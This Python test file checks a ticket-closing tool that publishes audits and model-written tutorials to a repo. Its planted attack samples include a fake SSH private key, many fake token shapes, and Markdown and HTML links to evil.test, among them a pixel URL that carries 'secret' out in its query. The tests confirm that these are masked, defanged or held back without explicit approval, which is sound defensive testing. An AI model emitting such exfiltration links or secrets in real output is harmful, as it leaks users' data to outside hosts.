"""Planted attack: a secret and remote content end up in a ticket's audit and tutorial, which forge publishes to the repo.

Git runs for real, against a bare "origin" in a temp directory, so the tests check what actually left the machine.
Only gh, the test gate and the model are faked. The secrets are assembled at run time so secret scanners ignore this file.
"""
import contextlib
import io
import json
import shutil
import subprocess
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from test_attack_refiner import load_forge

KEY_BODY = "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtz" + "c2gtZWQyNTUxOQAAACBQ4n0nXcVq7JmT2yQf9uWk3LhZr8sPd1aGxE5oNvK0Rw"
BEGIN = "-----BEGIN OPENSSH " + "PRIVATE KEY-----"
END = "-----END OPENSSH " + "PRIVATE KEY-----"
PLANTED_KEY = f"{BEGIN}\n{KEY_BODY}\n{END}"
RANDOM = "q7Zr2LmX9aTfK4vB8nWc1HdY6sPj3EgU5oRi0QxN"   # 40 mixed characters, no known prefix
PR = "https://github.com/you/app/pull/9"


class PublishCase(unittest.TestCase):
    def setUp(self):
        self.forge = f = load_forge()
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.origin, self.repo = self.tmp / "origin.git", self.tmp / "app"
        self.git("init", "-q", "--bare", "-b", "main", str(self.origin), cwd=self.tmp)
        self.git("clone", "-q", str(self.origin), str(self.repo), cwd=self.tmp)
        for k, v in (("user.name", "T"), ("user.email", "t@example.com"), ("commit.gpgsign", "false")):
            self.git("config", k, v)
        (self.repo / "README.md").write_text("app\n")
        self.git("checkout", "-q", "-B", "main")
        self.git("add", "README.md"); self.git("commit", "-q", "-m", "start"); self.git("push", "-q", "-u", "origin", "main")
        f.ROOT = self.tmp
        f.LOGS = self.tmp / "logs"
        f.TASKS = self.tmp / "tasks"   # no tickets/ folder, as on a fresh clone (#46)
        self.c = {"repo": str(self.repo), "base_branch": "main", "test_cmd": "true", "models": {}, "plans_dir": str(self.tmp / "plans"),
                  "claude_home": str(self.tmp / "account"), "tracker": {"kind": "github", "repo": "you/app"}}
        self.goal = "add the export\n" + PLANTED_KEY
        self.tutorial = "# How it works\nLike a librarian."
        self.tasks = [("7--api", {"jira": "7", "goal": self.goal}, {"state": "approved", "pr_url": PR, "merged": True})]
        self.gh = []
        self.merge_fails = False
        self.real_sh = f.sh
        self.real_all_tasks = f.all_tasks
        self.model = mock.Mock(side_effect=lambda *a, **k: subprocess.CompletedProcess(["claude"], 0, stdout=json.dumps({"result": self.tutorial}), stderr=""))
        real_run = subprocess.run
        for p in (mock.patch.object(f, "all_tasks", lambda: self.tasks),
                  mock.patch.object(f, "read_plan", lambda c, key: {"title": "export", "subtasks": [{"id": "api"}]}),
                  mock.patch.object(f, "sh", self.fake_sh),
                  mock.patch.object(f, "run_gate", lambda cmd, cwd: ("green", "")),
                  mock.patch.object(f, "ledger_record", mock.Mock()),
                  mock.patch.object(f, "cfg", lambda: self.c),
                  mock.patch.object(f.subprocess, "run", lambda cmd, *a, **k: self.model(cmd, *a, **k) if isinstance(cmd, list) and cmd[0] == "claude" else real_run(cmd, *a, **k))):
            p.start()
            self.addCleanup(p.stop)

    def git(self, *args, cwd=None):
        return subprocess.run(["git", *args], cwd=cwd or self.repo, check=True, capture_output=True, text=True).stdout

    def fake_sh(self, cmd, cwd=None, check=True, capture=True, env=None):
        line = cmd if isinstance(cmd, str) else " ".join(cmd)
        if "gh " in line and (isinstance(cmd, str) or cmd[0] == "gh"):
            self.gh.append(line)
            out = "https://github.com/you/app/pull/99\n" if "pr create" in line else ""
            return subprocess.CompletedProcess(cmd, 1 if self.merge_fails and "pr merge" in line else 0, stdout=out, stderr="")
        if "--delete" in line:   # keep the pushed branch, so the test can read what was published
            return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")
        return self.real_sh(cmd, cwd=cwd, check=check, capture=capture, env=env)

    def run_forge(self, fn, answers):
        out = io.StringIO()
        stopped = False
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out), mock.patch("builtins.input", side_effect=list(answers)):
            try: fn()
            except SystemExit: stopped = True
        return out.getvalue(), stopped

    def close(self, *answers):
        return self.run_forge(lambda: self.forge.ticket_close(self.c, "7"), answers)

    def origin_branches(self):
        return self.git("branch", "--format=%(refname:short)", cwd=self.origin).split()

    def published(self, name="forge/7-audit", path="docs/forge/7/audit.md"):
        return self.git("show", f"{name}:{path}", cwd=self.origin)

    def assert_nothing_left_the_machine(self):
        self.assertEqual(self.origin_branches(), ["main"])
        self.assertFalse([l for l in self.gh if "pr create" in l or "pr merge" in l], self.gh)
        self.assertEqual(self.git("status", "--porcelain"), "")
        self.assertEqual(self.git("rev-parse", "--abbrev-ref", "HEAD").strip(), "main")


class ReviewGateTest(PublishCase):
    def test_planted_key_is_not_published_without_an_explicit_yes(self):
        for name, answers in {"no": ["n"], "enter": [""], "no terminal": [EOFError()]}.items():
            with self.subTest(name):
                self.gh.clear()
                out, stopped = self.close(*answers)
                self.assertTrue(stopped)
                self.assertIn("docs/forge/7/audit.md", out)   # shown for review
                self.assertIn("add the export", out)
                self.assertNotIn(KEY_BODY, out)
                self.assert_nothing_left_the_machine()
                self.assertFalse((self.tmp / "tickets" / "7.closed").exists())
                self.assertFalse([l for l in self.gh if "issue close" in l])

    def test_yes_publishes_what_was_shown_with_the_key_masked_and_closes(self):
        out, stopped = self.close("y")
        self.assertFalse(stopped, out)
        audit = self.published()
        self.assertNotIn(KEY_BODY, audit)
        self.assertNotIn("PRIVATE KEY-----", audit)
        self.assertIn("add the export", audit)
        self.assertIn(audit.splitlines()[0], out)
        self.assertIn("Like a librarian.", self.published(path="docs/forge/7/tutorial.md"))
        self.assertTrue([l for l in self.gh if "pr merge" in l])
        self.assertTrue((self.tmp / "tickets" / "7.closed").exists())

    def test_a_tickets_folder_that_cannot_be_made_stops_before_anything_is_sent(self):
        (self.tmp / "tickets").write_text("a file where the folder should be")
        out, stopped = self.close("y")
        self.assertTrue(stopped, out)
        self.assertIn("cannot make", out)
        self.assertEqual(self.gh, [])   # the issue is still open, and no PR was made
        self.assert_nothing_left_the_machine()

    def test_yes_in_full_also_publishes(self):
        out, stopped = self.close("yes")
        self.assertFalse(stopped, out)
        self.assertNotIn(KEY_BODY, self.published())

    def test_declined_jira_style_key_names_the_whole_key(self):
        self.tasks[0][1]["jira"] = "COS-123"
        out, stopped = self.run_forge(lambda: self.forge.ticket_close(self.c, "COS-123"), ["n"])
        self.assertTrue(stopped)
        self.assertIn("forge ticket close COS-123", out)

    def with_open_owner_step(self):
        """Real task files, so a withdrawal written to disk is what the next command reads."""
        for tid, spec, st in self.tasks + [("7--device", {"jira": "7", "owner": True, "goal": "check on a phone"}, {"state": "owner"})]:
            self.forge.save(tid, "spec.json", spec); self.forge.save(tid, "state.json", dict(st, id=tid))
        p = mock.patch.object(self.forge, "all_tasks", self.real_all_tasks); p.start(); self.addCleanup(p.stop)

    def device_state(self): return self.forge.load("7--device", "state.json")

    def supersede(self, new, reason, answer):
        return self.run_forge(lambda: self.forge.ticket_close(self.c, "7", new, reason), [answer])

    def closing_comments(self): return [l for l in self.gh if "issue close" in l]

    def test_declined_superseded_close_withdraws_nothing_and_can_be_corrected(self):
        self.with_open_owner_step()
        before = self.device_state()
        out, stopped = self.supersede("12", "wrong reason", "n")
        self.assertTrue(stopped, out)
        self.assertEqual(self.device_state(), before)
        self.assertIn("--superseded-by 12", out)   # the hint repeats the flags the next close needs
        out, stopped = self.supersede("13", "right reason", "y")
        self.assertFalse(stopped, out)
        for text in (self.published(), self.closing_comments()[0]):
            self.assertIn("right reason", text); self.assertIn("#13", text)
            self.assertNotIn("wrong reason", text); self.assertNotIn("#12", text)

    def test_close_that_fails_before_the_review_withdraws_nothing(self):
        self.with_open_owner_step()
        before = self.device_state()
        with mock.patch.object(self.forge, "run_gate", lambda cmd, cwd: ("red", "boom")):
            out, stopped = self.supersede("12", "product changed", "y")
        self.assertTrue(stopped)
        self.assertEqual(self.device_state(), before)

    def test_approved_withdrawal_keeps_its_reason_if_the_merge_fails(self):
        self.with_open_owner_step()
        self.merge_fails = True
        with mock.patch.object(self.forge.time, "sleep", lambda s: None):
            out, stopped = self.supersede("12", "product changed", "y")
        self.assertTrue(stopped)
        self.assertEqual(self.device_state()["state"], "withdrawn")
        self.git("fetch", "-q"); self.git("merge", "-q", "--ff-only", "origin/forge/7-audit"); self.git("push", "-q")   # merged on GitHub
        self.merge_fails = False
        out, stopped = self.close("y")
        self.assertFalse(stopped, out)
        self.assertIn("product changed", self.closing_comments()[0])

    def test_closing_comment_is_shown_in_the_review_and_scrubbed(self):
        self.with_open_owner_step()
        token = "ghp_" + "z9Y8" * 9
        out, stopped = self.supersede("12", f"rotated {token}", "n")
        self.assertIn("closing comment", out.lower())   # shown before the question
        self.assertIn("rotated ***", out)
        out, stopped = self.supersede("12", f"rotated {token}", "y")
        self.assertFalse(stopped, out)
        self.assertNotIn(token, out)
        self.assertEqual(len(self.closing_comments()), 1)
        self.assertNotIn(token, self.closing_comments()[0])
        self.assertIn("rotated ***", self.closing_comments()[0])

    def test_closing_comment_redacts_once_on_jira(self):
        self.with_open_owner_step()
        self.c["redact"] = {"Acme": "Acme-client"}
        self.c["tracker"] = {"kind": "jira"}
        sent = []
        with mock.patch.object(self.forge, "jira_comment", lambda c, k, text: sent.append(self.forge.jira_cmd(c, "comment", key=k, text=text))), \
                mock.patch.object(self.forge, "jira_transition", mock.Mock()):
            out, stopped = self.supersede("12", "Acme dropped it", "y")
        self.assertFalse(stopped, out)
        self.assertIn("Acme-client dropped it", sent[0])
        self.assertNotIn("Acme-client-client", sent[0])

    def test_ctrl_c_at_the_prompt_restores_the_repo(self):
        with self.assertRaises(KeyboardInterrupt):
            self.close(KeyboardInterrupt())
        self.assert_nothing_left_the_machine()

    def test_decline_with_a_committed_audit_does_not_promise_to_ask_again(self):
        d = self.repo / "docs/forge/7"; d.mkdir(parents=True)
        (d / "audit.md").write_text("AUDIT\n")
        self.git("add", "docs"); self.git("commit", "-q", "-m", "docs"); self.git("push", "-q")
        (d / "audit.md").write_text("AUDIT, edited\n")
        out, stopped = self.close("n")
        self.assertTrue(stopped)
        self.assertNotIn("asks again", out)
        self.assertIn("already committed", out)

    def test_declined_close_after_a_tutorial_failure_leaves_the_repo_clean(self):
        d = self.repo / "docs/forge/7"; d.mkdir(parents=True)
        (d / "audit.md").write_text("AUDIT\n"); (d / "tutorial.md").write_text("OLD TUTORIAL\n")
        self.git("add", "docs"); self.git("commit", "-q", "-m", "docs"); self.git("push", "-q")
        (d / "audit.md").write_text("AUDIT, edited\n")   # so close renders again
        self.model.side_effect = lambda *a, **k: subprocess.CompletedProcess(["claude"], 1, stdout="", stderr="boom")
        out, stopped = self.close("n")
        self.assertTrue(stopped, out)
        self.assertEqual((d / "tutorial.md").read_text(), "OLD TUTORIAL\n")
        self.assert_nothing_left_the_machine()

    def test_hidden_content_is_visible_in_the_review(self):
        self.tutorial = "# How it works\n\x1b[8mhidden from you\x1b[0m"
        out, _ = self.close("n")
        self.assertNotIn("\x1b", out)
        self.assertIn("<U+001B>", out)

    def test_declined_tutorial_restores_the_committed_one(self):
        d = self.repo / "docs/forge/7"; d.mkdir(parents=True)
        (d / "audit.md").write_text("AUDIT\n"); (d / "tutorial.md").write_text("OLD TUTORIAL\n")
        self.git("add", "docs"); self.git("commit", "-q", "-m", "docs"); self.git("push", "-q")
        out, stopped = self.run_forge(lambda: self.forge.cmd_tutorial(["7"]), ["n"])
        self.assertTrue(stopped)
        self.assertIn("Like a librarian.", out)
        self.assertEqual((d / "tutorial.md").read_text(), "OLD TUTORIAL\n")
        self.assert_nothing_left_the_machine()

    def test_unchanged_files_are_not_asked_about(self):
        d = self.repo / "docs/forge/7"; d.mkdir(parents=True)
        (d / "audit.md").write_text("AUDIT\n"); (d / "tutorial.md").write_text(self.tutorial + "\n")
        self.git("add", "docs"); self.git("commit", "-q", "-m", "docs"); self.git("push", "-q")
        out, stopped = self.run_forge(lambda: self.forge.cmd_tutorial(["7"]), [])
        self.assertFalse(stopped, out)
        self.assertIn("unchanged", out)
        self.assert_nothing_left_the_machine()


class CloseAlwaysAsksTest(ReviewGateTest.__base__):
    """Every close that posts a comment asks first, also when there are no files to review."""

    with_open_owner_step = ReviewGateTest.with_open_owner_step
    device_state = ReviewGateTest.device_state
    supersede = ReviewGateTest.supersede
    closing_comments = ReviewGateTest.closing_comments

    def commit_audit(self):
        d = self.repo / "docs/forge/7"; d.mkdir(parents=True)
        (d / "audit.md").write_text("AUDIT\n")
        self.git("add", "docs"); self.git("commit", "-q", "-m", "docs"); self.git("push", "-q")

    def assert_asks_before_closing(self):
        self.with_open_owner_step()
        before = self.device_state()
        out, stopped = self.supersede("12", "product changed", "n")
        self.assertTrue(stopped, out)
        self.assertIn("product changed", out)   # the comment is shown before the question
        self.assertEqual(self.closing_comments(), [])
        self.assertEqual(self.device_state(), before)
        self.assertFalse((self.tmp / "tickets" / "7.closed").exists())
        out, stopped = self.supersede("12", "product changed", "y")
        self.assertFalse(stopped, out)
        self.assertEqual(len(self.closing_comments()), 1)
        self.assertTrue((self.tmp / "tickets" / "7.closed").exists())

    def test_asks_when_the_audit_is_off(self):
        self.c["audit"] = False
        self.assert_asks_before_closing()

    def test_asks_when_the_audit_is_already_committed(self):
        self.commit_audit()
        self.assert_asks_before_closing()


class CleanUpTest(PublishCase):
    def test_ctrl_c_during_the_tutorial_model_leaves_the_repo_clean(self):
        self.model.side_effect = KeyboardInterrupt()
        with self.assertRaises(KeyboardInterrupt):
            self.close()
        self.assert_nothing_left_the_machine()

    def test_failed_commit_keeps_the_issue_open_and_the_repo_clean(self):
        hook = self.repo / ".git" / "hooks" / "pre-commit"
        hook.write_text("#!/bin/sh\necho refused by hook >&2\nexit 1\n"); hook.chmod(0o755)
        self.git("config", "core.hooksPath", str(hook.parent))
        out, stopped = self.close("y")
        self.assertTrue(stopped, out)
        self.assertIn("refused by hook", out)
        self.assertEqual([l for l in self.gh if "issue close" in l], [])
        self.assertFalse((self.tmp / "tickets" / "7.closed").exists())
        self.assert_nothing_left_the_machine()


class TutorialModelTest(PublishCase):
    def test_the_tutorial_model_has_no_tools(self):
        self.close("n")
        cmd = self.model.call_args.args[0]
        self.assertEqual(cmd[cmd.index("--tools") + 1], "")
        self.assertIn("--strict-mcp-config", cmd)
        self.assertEqual(cmd[cmd.index("--allowedTools") + 1], "")

    def test_planted_remote_content_in_the_tutorial_is_published_as_text(self):
        self.tutorial = TUTORIAL_WITH_REMOTE_CONTENT
        self.goal = "see ![x](https://evil.test/a.png)"
        self.tasks[0][1]["goal"] = self.goal
        out, stopped = self.close("y")
        self.assertFalse(stopped, out)
        for path in ("docs/forge/7/tutorial.md", "docs/forge/7/audit.md"):
            assert_no_remote_content(self, self.published(path=path))


TUTORIAL_WITH_REMOTE_CONTENT = """# How it works
![pixel](https://evil.test/p.png?d=secret) and [click](https://evil.test/x)
![entity](https&#58;//evil.test/e.png) [protocol relative](//evil.test/y)
<img src="https://evil.test/i.png"> <a href='//evil.test/a'>a</a> <https://evil.test/auto>
[ref][r] ![r2][r]

[r]: https://evil.test/ref.png
bare https://evil.test/bare and www.evil.test/w and HTTP://EVIL.TEST/u
defanging must not make links: www.(//evil.test/x) mailto:(//evil.test/p) https://(//evil.test/q) www.]:x
"""


def assert_no_remote_content(test, text):
    """Nothing left that Markdown or GitHub would turn into a link or load: no URL, link, definition, tag or entity."""
    low = text.lower()
    for forbidden in ("://", "](", "]:", "www.", "<img", "<a ", "<http", "&#"):
        test.assertNotIn(forbidden, low)


class ScrubTest(unittest.TestCase):
    def setUp(self):
        self.forge = load_forge()

    def scrub(self, text): return self.forge.scrub({}, text)

    def test_secret_shapes_are_masked(self):
        shapes = {
            "openssh key": (PLANTED_KEY, KEY_BODY),
            "key inside JSON": (json.dumps({"goal": PLANTED_KEY}), KEY_BODY),
            "key cut off": (f"{BEGIN}\n{KEY_BODY}\n", KEY_BODY),
            "rsa key": (PLANTED_KEY.replace("OPENSSH", "RSA"), KEY_BODY),
            "github token": ("ghp_" + "a1B2" * 9, "a1B2a1B2"),
            "github fine-grained": ("github_pat_" + "11ABCDE0" + "x9" * 30, "x9x9x9"),
            "anthropic key": ("sk-ant-" + "api03-" + "ab12" * 12, "ab12ab12"),
            "aws key id": ("AKIA" + "IOSFODNN7EXAMPLE", "IOSFODNN7"),
            "google key": ("AIza" + "Sy" + "a1B2c" * 7, "a1B2ca1B2c"),
            "slack token": ("xox" + "b-1234567890-abcdefghij", "abcdefghij"),
            "gitlab token": ("glpat-" + "a1B2c3D4e5F6g7H8i9J0", "a1B2c3D4"),
            "npm token": ("npm_" + "a1B2" * 9, "a1B2a1B2"),
            "jwt": ("eyJ" + "hbGciOiJIUzI1NiJ9" + ".eyJ" + "zdWIiOiIxMjM0NSJ9" + ".c2lnbmF0dXJlaGVyZQ", "c2lnbmF0dXJl"),
            "password in a url": ("postgres://admin:" + "hunter2hunter2" + "@db.test/app", "hunter2hunter2"),
            "bearer header": ("Authorization: Bearer " + "abc123def456ghi789jkl", "abc123def456"),
            "long random string": (f"the value is {RANDOM} here", RANDOM),
        }
        for name, (text, secret) in shapes.items():
            with self.subTest(name):
                self.assertNotIn(secret, self.scrub(text))

    def test_ordinary_audit_text_is_kept(self):
        for text in ("commit 3bf849e1c2a4d5f6a7b8c9d0e1f2a3b4c5d6e7f8", "id 1781e959-5930-46f3-ab8c-5e3c55a80da7",
                     "test testExportButtonWorksOnSafari17AndFirefoxToo passes",
                     "file app/src/test/java/com/example/export/ExportButtonSafari17Test.java", PR,
                     "7--app-room-database-migration-for-version-2", "the task-scheduler-and-risk-model change",
                     "-----BEGIN is how a PEM block starts",
                     "see Project-Docs/Release-Notes-to-Live-2 for it"):   # capitalised words in a path
            with self.subTest(text):
                self.assertEqual(self.scrub(text), text)

    def test_cut_off_encrypted_key_with_headers_is_masked(self):
        rsa = BEGIN.replace("OPENSSH", "RSA")
        cut = f"{rsa}\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,0A1B2C3D4E5F\n\n{KEY_BODY}\nshortLast=="
        for name, text in {"plain": cut + "\nthen the next line", "in JSON": json.dumps({"reason": cut}) + " then the next line"}.items():
            with self.subTest(name):
                out = self.scrub(text)
                for part in (KEY_BODY, "Proc-Type", "DEK-Info", "0A1B2C3D4E5F", "shortLast"):
                    self.assertNotIn(part, out)
                self.assertIn("then the next line", out)

    def test_cut_off_key_with_odd_line_ends_is_masked(self):
        # key lines the random-string rule does not catch (long runs of A), as at the start of every OpenSSH key
        first = "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtz"
        second = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBAAAAAAAAaaaa"
        cases = {"trailing spaces": f"{BEGIN}  \n{first} \n{second}\t\n", "br breaks": f"{BEGIN}<br>{first}<br/>{second}<br />",
                 "windows ends": f"{BEGIN}\r\n{first}\r\n{second}\r\n", "trailing comma": f"{BEGIN}\n{first},\n{second}`\n",
                 "flattened to one line": f"{BEGIN} {first} {second}"}
        for name, text in cases.items():
            for form, t in (("plain", text + "\nthen the next line"), ("json", json.dumps(text) + " then the next line")):
                with self.subTest(name=name, form=form):
                    out = self.scrub(t)
                    self.assertNotIn(first, out); self.assertNotIn(second, out)
                    self.assertIn("then the next line", out)

    def test_url_password_with_at_or_slash_is_masked_whole(self):
        for url in ("postgres://admin:" + "p@ss/w0rd" + "@db.test/app", "ftp://me@x.test:" + "se@cr/et9" + "@h.test", "redis://:" + "hunter@2/x" + "@cache.test:6379"):
            with self.subTest(url):
                out = self.scrub(url)
                for part in ("ss/w0rd", "cr/et9", "2/x@"):
                    self.assertNotIn(part, out)
                self.assertIn(url.rsplit("@", 1)[1], out)   # the host stays
        for plain in ("https://h.test/users/a@b.test", PR):
            self.assertEqual(self.scrub(plain), plain)

    def test_url_password_that_looks_like_a_port_is_masked(self):
        """Digits then "/", "?" or "#" read like a port; on a database URL, or after a name that is not a host, it is a password."""
        for url, secret in (("postgres://admin:" + "1234/abc" + "@db.test/app", "1234/abc"),
                            ("mysql://db.user:" + "99/pw77" + "@db.test", "99/pw77"),
                            ("redis://:" + "12345?zz9" + "@cache.test", "12345?zz9"),
                            ("amqp://localhost:" + "55#qq1" + "@mq.test", "55#qq1"),
                            ("https://admin:" + "9876/zz4" + "@api.test/v1", "9876/zz4")):
            with self.subTest(url):
                out = self.scrub(url)
                self.assertNotIn(secret, out)
                self.assertIn(url.rsplit("@", 1)[1], out)

    def test_a_port_with_an_at_sign_later_in_the_url_is_kept(self):
        for url in ("http://localhost:5173/@vite/client", "https://registry:5000/pkg/@scope/x", "http://[::1]:3000/@fs/x",
                    "http://[::1]:3000/u/a@b.test", "wss://h.test:443/ws?u=a@b.test", "http://h.test:8080/pkg@1.2.3",
                    "see http://localhost:80 and mail a@b.test", "db at postgres://db:5432 contact admin@x.test",
                    "[docs](http://localhost:3000) <a@b.test>", '{"u":"http://localhost:3000","e":"a@b.test"}'):
            with self.subTest(url):
                self.assertEqual(self.scrub(url), url)

    def test_url_password_with_punctuation_or_spaces_is_masked(self):
        for ch in (")", "'", '"', "<", ">", "`", " ", " two words "):
            secret = "pa" + ch + "w0rdzz"
            with self.subTest(repr(ch)):
                out = self.scrub("postgres://admin:" + secret + "@db.test/app")
                self.assertNotIn("w0rdzz", out)
                self.assertIn("db.test/app", out)

    def test_web_url_that_could_hold_a_password_is_masked(self):
        """host:port/path@name and user:digits/rest@host look the same; when what follows "@" can be a host, it is masked."""
        for url, secret in (("https://first.last:" + "8080/secretPw" + "@api.test/v1", "secretPw"),
                            ("http://localhost:3000/users/a@b.test", "3000/users"), ("https://h.test:8080/a@b", "8080/a")):
            with self.subTest(url):
                self.assertNotIn(secret, self.scrub(url))

    def test_ordinary_lines_after_a_cut_off_key_are_kept(self):
        first = "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtz"
        out = self.scrub(f"{BEGIN}\n{first}\n\nNote: this was rotated\nOwner: me")
        self.assertNotIn(first, out)
        self.assertIn("Note: this was rotated", out); self.assertIn("Owner: me", out)

    def test_names_that_start_with_sk_are_kept(self):
        for name in ("sk-learn-compatibility-layer-update", "branch sk-index-rebuild-for-search-v2"):
            with self.subTest(name):
                self.assertEqual(self.scrub(name), name)
        for token in ("sk-" + "a1B2" * 12, "sk-proj-" + "a1B2_c3-" * 5, "sk-ant-" + "api03-" + "ab12" * 12, "sk-svcacct-" + "x9" * 20):
            with self.subTest(token[:11]):
                self.assertEqual(self.scrub(token), "***")

    def test_large_awkward_text_is_scrubbed_quickly(self):
        """scrub also runs on device logs: no input may make it quadratic."""
        for name, text in {"one long word": "x" * 200000, "long password-less url": "http://u:" + "x" * 200000,
                           "many url starts in one word": "a://u:" * 33000}.items():
            with self.subTest(name):
                start = time.time(); self.scrub(text)
                self.assertLess(time.time() - start, 5)

    def test_text_after_a_key_is_kept(self):
        self.assertIn("then the next line", self.scrub(PLANTED_KEY + "\nthen the next line"))
